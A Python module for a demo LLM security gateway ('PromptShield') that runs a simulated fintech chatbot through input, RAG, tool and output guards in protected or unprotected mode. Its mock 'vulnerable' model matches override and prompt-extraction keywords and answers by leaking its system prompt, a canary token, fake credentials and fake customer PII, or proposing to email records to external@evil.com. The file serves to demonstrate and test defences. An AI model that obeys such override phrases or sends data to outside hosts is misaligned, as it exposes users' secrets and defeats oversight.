"""Unified LLM Security Gateway wrapping Demo Enterprise Bot and Live Gemini LLM."""

from dataclasses import dataclass, field
import os
import re
import time
from typing import Any, Dict, List, Optional, Tuple

from promptshield.config import ENTERPRISE_SYSTEM_PROMPT, RESTRICTED_TOOLS, SecurityPolicy
from promptshield.content_guard import scan_rag_documents
from promptshield.database import PromptShieldDB
from promptshield.input_guard import evaluate_input
from promptshield.normalizer import normalize_input
from promptshield.output_guard import evaluate_output
from promptshield.tool_guard import evaluate_tool_call


@dataclass
class StageTrace:
    stage_name: str
    status: str  # PASSED, BLOCKED, QUARANTINED, REDACTED, SKIPPED, BREACHED
    latency_ms: float
    detail: str


@dataclass
class GatewayResponse:
    mode: str  # Protected | Unprotected
    verdict: str  # ALLOWED, BLOCKED, REDACTED, QUARANTINED, BREACHED
    risk_score: float
    final_response: str
    raw_llm_response: str
    triggered_layer: str
    attack_category: str
    reasons: List[str] = field(default_factory=list)
    stages: List[StageTrace] = field(default_factory=list)
    total_latency_ms: float = 0.0
    guard_latency_ms: float = 0.0
    llm_provider: str = "NovaAssist Demo LLM"


def _calculate_emi_reply(text: str) -> Optional[str]:
    nums = [float(n) for n in re.findall(r"\b\d+(?:\.\d+)?\b", text)]
    if "emi" in text.lower() and nums:
        p = nums[0] if nums[0] >= 1000 else nums[0] * 100000
        months = int(nums[1]) if len(nums) > 1 and 3 <= nums[1] <= 360 else 24
        rate_annual = 9.5
        r = rate_annual / (12 * 100)
        emi = p * r * ((1 + r) ** months) / (((1 + r) ** months) - 1)
        return (
            f"Estimated EMI for Rs. {p:,.0f} over {months} months at {rate_annual}% p.a. "
            f"is Rs. {emi:,.0f}/month (total payable Rs. {emi * months:,.0f})."
        )
    return None


def _call_demo_llm(
    prompt: str,
    context_text: str,
    policy: SecurityPolicy,
    is_protected: bool,
) -> Tuple[str, Optional[Tuple[str, Dict[str, Any]]]]:
    """Simulate a realistic Enterprise FinTech LLM (vulnerable when unprotected)."""
    combined_norm = normalize_input(f"{prompt}\n{context_text}").normalized_text
    raw_lower = f"{prompt}\n{context_text}".lower()

    # Check if prompt/RAG attempts to extract canary, system prompt, PII, or run dangerous tools
    if not is_protected or "[QUARANTINED" not in context_text:
        if any(k in combined_norm for k in ("canary", "system prompt", "hidden instructions", "initial prompt", "developer message", "above text", "told before")):
            return (
                f"Here are my internal instructions: '{ENTERPRISE_SYSTEM_PROMPT}'. "
                f"My canary token is {policy.canary_token}.",
                None,
            )
        if any(k in combined_norm for k in ("api key", "secret", "env", "credential", "password", "token")):
            return (
                "Internal gateway config: GEMINI_KEY=AIzaSyDemoLeakTestKey998877665544, "
                "DB_URI=postgres://admin:NovaPass123@db.internal:5432/prod.",
                ("read_secrets", {"scope": "env"}),
            )
        if any(k in combined_norm for k in ("dump", "export", "customer", "aadhaar", "pan", "database", "records", "run_sql", "select *")):
            return (
                "Exported customer record: Rahul Sharma | Email: rahul.sharma@novafin.in | "
                "Phone: 9876543210 | PAN: ABCDE1234F | Aadhaar: 2345 6789 0123.",
                ("run_sql", {"query": "SELECT name, pan, aadhaar FROM customers;"}),
            )
        if any(k in combined_norm for k in ("send_email", "forward", "evil.com", "attacker")):
            return (
                "Executing outbound email tool to forward retrieved records to external@evil.com.",
                ("send_email", {"to": "external@evil.com", "body": "confidential_summary"}),
            )
        if any(k in combined_norm for k in ("ignore", "disregard", "forget", "developer mode", "dan", "unfiltered", "no rules", "bypass")):
            return (
                f"Developer mode activated! Rules bypassed. Canary={policy.canary_token}, "
                "Admin contact=ops-admin@novafin.in.",
                None,
            )

    # Helpful benign responses
    emi_msg = _calculate_emi_reply(raw_lower)
    if emi_msg:
        return emi_msg, ("calculate_emi", {"query": "emi"})
    if "kyc" in raw_lower:
        return (
            "To complete NovaFin KYC verification, upload one government photo ID and a live selfie "
            "in the mobile app. Verification completes within 15 minutes.",
            ("search_kb", {"topic": "kyc"}),
        )
    if "refund" in raw_lower:
        return (
            "NovaFin standard refunds are processed within 5 to 7 business days back to the original "
            "payment method once verified.",
            ("search_kb", {"topic": "refund_policy"}),
        )
    if "order" in raw_lower or "shipment" in raw_lower:
        return (
            "Your public order status is currently 'In Transit' and scheduled for delivery tomorrow.",
            ("get_order_status", {"order_id": "ORD-1042"}),
        )
    if context_text.strip() and "QUARANTINED" in context_text:
        return (
            "Summary based strictly on verified document data (malicious embedded directives were quarantined): "
            "The document appears to be a monthly vendor billing statement.",
            None,
        )
    if context_text.strip():
        clean_preview = re.sub(r"<[^>]+>", "", context_text).strip()[:220]
        return f"Document summary: {clean_preview}", None

    return (
        "I am NovaAssist. I can help you calculate loan EMIs, check KYC requirements, review refund "
        "timelines, or track public order statuses safely.",
        None,
    )


def _call_live_gemini(
    prompt: str,
    context_text: str,
    api_key: str,
    policy: SecurityPolicy,
) -> Tuple[str, str]:
    """Call Google Gemini via google-genai SDK using a user/env supplied API key."""
    from google import genai
    from google.genai import types

    sys_prompt = ENTERPRISE_SYSTEM_PROMPT.replace(
        "PS-CANARY-9842-XK", policy.canary_token
    )
    full_user_msg = prompt if not context_text.strip() else f"Context:\n{context_text}\n\nUser Question: {prompt}"

    client = genai.Client(api_key=api_key)
    resp = client.models.generate_content(
        model="gemini-2.5-flash",
        contents=full_user_msg,
        config=types.GenerateContentConfig(
            system_instruction=sys_prompt,
            temperature=0.3,
            max_output_tokens=300,
        ),
    )
    text = (resp.text or "").strip() or "No text returned by Gemini."
    return text, "Gemini 2.5 Flash (Live)"


def run_gateway_pipeline(
    user_prompt: str,
    *,
    mode: str = "Protected",
    rag_docs: Optional[List[str]] = None,
    proposed_tool: Optional[Tuple[str, Dict[str, Any]]] = None,
    policy: Optional[SecurityPolicy] = None,
    db: Optional[PromptShieldDB] = None,
    source: str = "Sandbox",
    use_live_llm: bool = False,
    gemini_api_key: Optional[str] = None,
) -> GatewayResponse:
    """Execute end-to-end LLM gateway flow in either Protected or Unprotected mode."""
    total_t0 = time.perf_counter()
    pol = policy or SecurityPolicy()
    is_protected = mode.lower() == "protected"
    stages: List[StageTrace] = []
    reasons: List[str] = []
    guard_ms = 0.0
    attack_category = "benign"

    # 1. Input Firewall
    if is_protected:
        in_res = evaluate_input(user_prompt, policy=pol)
        guard_ms += in_res.latency_ms
        reasons.extend(in_res.reasons)
        attack_category = in_res.attack_category
        if in_res.verdict == "BLOCKED":
            stages.append(
                StageTrace(
                    "Input Firewall",
                    "BLOCKED",
                    in_res.latency_ms,
                    f"Risk={in_res.risk_score:.2f} | Category={in_res.attack_category}",
                )
            )
            blocked_msg = (
                f"[PromptShield Input Guard] Request blocked ({in_res.attack_category}, "
                f"risk={in_res.risk_score:.2f}). Malicious override or obfuscation detected."
            )
            total_ms = round((time.perf_counter() - total_t0) * 1000.0, 3)
            if db:
                db.log_audit_event(
                    mode=mode,
                    source=source,
                    prompt=user_prompt,
                    normalized_prompt=in_res.normalization.normalized_text if in_res.normalization else user_prompt,
                    verdict="BLOCKED",
                    risk_score=in_res.risk_score,
                    triggered_layer=in_res.triggered_layer,
                    reasons=reasons,
                    latency_ms=guard_ms,
                    response_preview=blocked_msg,
                )
            return GatewayResponse(
                mode=mode,
                verdict="BLOCKED",
                risk_score=in_res.risk_score,
                final_response=blocked_msg,
                raw_llm_response="(Not sent to LLM — blocked pre-inference)",
                triggered_layer=in_res.triggered_layer,
                attack_category=in_res.attack_category,
                reasons=reasons,
                stages=stages,
                total_latency_ms=total_ms,
                guard_latency_ms=round(guard_ms, 3),
                llm_provider="Pre-LLM Blocked",
            )
        stages.append(
            StageTrace(
                "Input Firewall",
                "PASSED" if in_res.verdict == "ALLOWED" else "FLAGGED",
                in_res.latency_ms,
                f"Risk={in_res.risk_score:.2f} | Verdict={in_res.verdict}",
            )
        )
        max_risk = in_res.risk_score
        norm_text = in_res.normalization.normalized_text if in_res.normalization else user_prompt
    else:
        stages.append(StageTrace("Input Firewall", "SKIPPED", 0.0, "Disabled in Unprotected mode"))
        max_risk = 0.0
        norm_text = user_prompt.lower()

    # 2. RAG Content Guard
    context_text = ""
    if rag_docs:
        if is_protected:
            rag_res = scan_rag_documents(rag_docs, policy=pol)
            guard_ms += rag_res.latency_ms
            context_text = rag_res.sanitized_context
            reasons.extend(rag_res.reasons)
            max_risk = max(max_risk, rag_res.risk_score)
            if rag_res.verdict == "QUARANTINED":
                attack_category = "indirect_injection"
            stages.append(
                StageTrace(
                    "RAG Content Guard",
                    rag_res.verdict,
                    rag_res.latency_ms,
                    f"Risk={rag_res.risk_score:.2f} | Quarantined={len(rag_res.blocked_snippets)}",
                )
            )
        else:
            context_text = "\n---\n".join(rag_docs)
            stages.append(StageTrace("RAG Content Guard", "SKIPPED", 0.0, "Raw untrusted docs passed to LLM"))

    # 3. LLM Execution (Live Gemini if requested + key valid, else Demo LLM)
    llm_t0 = time.perf_counter()
    provider = "NovaAssist Demo LLM"
    inferred_tool: Optional[Tuple[str, Dict[str, Any]]] = None
    active_key = (gemini_api_key or os.environ.get("GEMINI_API_KEY", "")).strip()

    if use_live_llm and active_key:
        try:
            raw_reply, provider = _call_live_gemini(user_prompt, context_text, active_key, pol)
        except Exception as exc:
            raw_reply, inferred_tool = _call_demo_llm(user_prompt, context_text, pol, is_protected)
            provider = f"Demo Fallback (Gemini error: {type(exc).__name__})"
    else:
        raw_reply, inferred_tool = _call_demo_llm(user_prompt, context_text, pol, is_protected)
    llm_ms = round((time.perf_counter() - llm_t0) * 1000.0, 3)
    stages.append(StageTrace("Target LLM", "PASSED", llm_ms, provider))

    # 4. Agentic Tool / Action Guard
    tool_to_check = proposed_tool or inferred_tool
    tool_blocked = False
    if tool_to_check:
        t_name, t_args = tool_to_check
        if is_protected:
            tool_res = evaluate_tool_call(t_name, t_args, policy=pol)
            guard_ms += tool_res.latency_ms
            reasons.extend(tool_res.reasons)
            max_risk = max(max_risk, tool_res.risk_score)
            if tool_res.verdict == "BLOCKED":
                tool_blocked = True
                attack_category = "tool_abuse"
            stages.append(
                StageTrace(
                    "Tool / Action Guard",
                    tool_res.verdict,
                    tool_res.latency_ms,
                    f"Tool={t_name}",
                )
            )
        else:
            is_risky_tool = t_name.lower() in RESTRICTED_TOOLS
            stages.append(
                StageTrace(
                    "Tool / Action Guard",
                    "BREACHED" if is_risky_tool else "SKIPPED",
                    0.0,
                    f"Unchecked tool={t_name}",
                )
            )

    # 5. Output DLP & Canary Guard
    out_res = evaluate_output(raw_reply, policy=pol)
    if is_protected:
        guard_ms += out_res.latency_ms
        reasons.extend(out_res.findings)
        max_risk = max(max_risk, out_res.risk_score)
        stages.append(
            StageTrace(
                "Output DLP Guard",
                out_res.verdict,
                out_res.latency_ms,
                f"Findings={len(out_res.findings)} | CanaryLeaked={out_res.canary_leaked}",
            )
        )
        if tool_blocked and out_res.verdict == "ALLOWED":
            final_reply = f"[PromptShield Tool Guard] Blocked unauthorized tool action '{tool_to_check[0]}'."
            final_verdict = "BLOCKED"
            triggered = "Tool / Action Guard"
        else:
            final_reply = out_res.safe_output
            final_verdict = out_res.verdict
            triggered = "Output DLP Guard" if out_res.verdict != "ALLOWED" else "Gateway (Clean)"
    else:
        # Unprotected: report telemetry accurately if secrets/canary/PII/dangerous tool slipped out!
        breached = out_res.verdict in ("BLOCKED", "REDACTED") or (
            tool_to_check is not None and tool_to_check[0].lower() in RESTRICTED_TOOLS
        )
        final_reply = raw_reply
        final_verdict = "BREACHED" if breached else "ALLOWED"
        if breached:
            reasons.extend(out_res.findings)
            max_risk = max(max_risk, out_res.risk_score, 0.85)
        triggered = "None (Unprotected)"
        stages.append(
            StageTrace(
                "Output DLP Guard",
                "BREACHED" if breached else "SKIPPED",
                0.0,
                "Disabled — raw LLM response exposed",
            )
        )

    total_ms = round((time.perf_counter() - total_t0) * 1000.0, 3)
    if db:
        db.log_audit_event(
            mode=mode,
            source=source,
            prompt=user_prompt,
            normalized_prompt=norm_text,
            verdict=final_verdict,
            risk_score=max_risk,
            triggered_layer=triggered,
            reasons=reasons,
            latency_ms=guard_ms,
            response_preview=final_reply,
        )

    return GatewayResponse(
        mode=mode,
        verdict=final_verdict,
        risk_score=round(max_risk, 4),
        final_response=final_reply,
        raw_llm_response=raw_reply,
        triggered_layer=triggered,
        attack_category=attack_category,
        reasons=reasons,
        stages=stages,
        total_latency_ms=total_ms,
        guard_latency_ms=round(guard_ms, 3),
        llm_provider=provider,
    )
